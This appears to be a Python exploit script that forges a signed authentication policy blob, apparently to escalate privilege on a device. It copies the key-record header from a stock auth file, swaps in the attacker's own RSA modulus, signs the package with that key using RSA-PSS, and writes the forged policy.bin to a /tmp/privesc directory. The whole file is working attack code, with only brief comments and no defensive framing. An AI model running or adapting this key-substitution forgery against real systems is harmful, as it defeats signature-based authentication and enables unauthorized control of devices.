import hashlib, struct, subprocess, sys
from pathlib import Path

AUTH = Path('/vercel/sandbox/uploads/5af387d2-17ad-4638-9c5c-5c719ea146a3/original/auth_sv5.auth')
OUT = Path('/tmp/privesc')
KEY = OUT / 'key.pem'

auth = AUTH.read_bytes()
stock_block = auth[0x1ac:0x1ac+0x20c]
assert len(stock_block) == 0x20c and stock_block[0] == 3

modhex = subprocess.check_output(['openssl', 'rsa', '-in', str(KEY), '-modulus', '-noout'], stderr=subprocess.DEVNULL).decode().strip().split('=',1)[1]
mod = bytes.fromhex(modhex)
assert len(mod) == 0x100

# Key record: stock header (type 3, size 0x100, e=65537) + our modulus.
keyrec = bytearray(stock_block[:0x10c])
keyrec += mod
assert len(keyrec) == 0x20c

SB = 0x6c
PKG_LEN = 0x9c4
TOTAL = SB + PKG_LEN

root = bytearray(auth[:0x38])
root[0x1b] = 5
struct.pack_into('<I', root, 0x20, TOTAL)
struct.pack_into('<I', root, 0x24, 0x40000)
struct.pack_into('<I', root, 0x28, SB)
struct.pack_into('<I', root, 0x2c, PKG_LEN)
struct.pack_into('<I', root, 0x30, 0)
struct.pack_into('<I', root, 0x34, 0xc2600000)

tag4 = bytearray(0x34)
tag4[0:4] = b'MMM\x02'
struct.pack_into('<H', tag4, 4, 0x34)
struct.pack_into('<H', tag4, 6, 4)
tag4[8:12] = b'SCTL'
tag4[12:16] = b'CERT'
# +0x10..+0x2f zero = expected against 0x1033e4 in emulator
struct.pack_into('<I', tag4, 0x30, 1)  # bit0 set, bit7 clear

blob = bytearray(SB + PKG_LEN)
blob[0:0x38] = root
blob[0x38:0x6c] = tag4
pkg = 0x6c

struct.pack_into('<I', blob, pkg + 0, 7)  # subtype 7

# Node A: type 3, first, length 0x350 at pkg+4.
A = pkg + 4
blob[A:A+4] = struct.pack('<I', 0xe291f358)
struct.pack_into('<H', blob, A+8, 0x350)
struct.pack_into('<I', blob, A+0xc, 0x00030000)
kr_at = pkg + 0x18
blob[kr_at:kr_at+0x20c] = keyrec
main_hash = hashlib.sha256(blob[:SB]).digest()
blob[pkg + 0x22c:pkg + 0x22c + 0x20] = main_hash

# Sign package+4 .. package+0x24b (0x248 bytes) with our key, PSS saltlen 32.
data = bytes(blob[pkg+4:pkg+0x24c])
(OUT / 'pss_data.bin').write_bytes(data)
subprocess.check_call([
    'openssl','pkeyutl','-sign','-inkey',str(KEY),'-in',str(OUT/'pss_data.bin'),
    '-out',str(OUT/'pss_sig.bin'),'-rawin','-digest','sha256',
    '-pkeyopt','rsa_padding_mode:pss','-pkeyopt','rsa_pss_saltlen:32'])
sig = (OUT / 'pss_sig.bin').read_bytes()
assert len(sig) == 0x100, len(sig)
blob[pkg+0x24c:pkg+0x34c] = sig

# Node B: type 1, length 0x52c at pkg+0x354, stock block at +0x10.
B = pkg + 0x354
assert B == 0x6c + 0x354
blob[B:B+4] = struct.pack('<I', 0xe291f358)
struct.pack_into('<H', blob, B+8, 0x52c)
struct.pack_into('<I', blob, B+0xc, 0x00010000)
blob[B+0x10:B+0x10+0x20c] = stock_block
struct.pack_into('<H', blob, B+0x428, 1)
struct.pack_into('<H', blob, B+0x42a, 0x1f)

# Node C: type 4, length 0x144 at pkg+0x880.
C = pkg + 0x880
blob[C:C+4] = struct.pack('<I', 0xe291f358)
struct.pack_into('<H', blob, C+8, 0x144)
struct.pack_into('<I', blob, C+0xc, 0x00040000)

assert len(blob) == TOTAL
(OUT / 'policy.bin').write_bytes(blob)
(OUT / 'stock_block.bin').write_bytes(stock_block)
print('built', len(blob), 'stock hash', hashlib.sha256(stock_block).hexdigest())
print('main hash', main_hash.hex())
print('keyrec modulus tail', mod[-8:].hex())
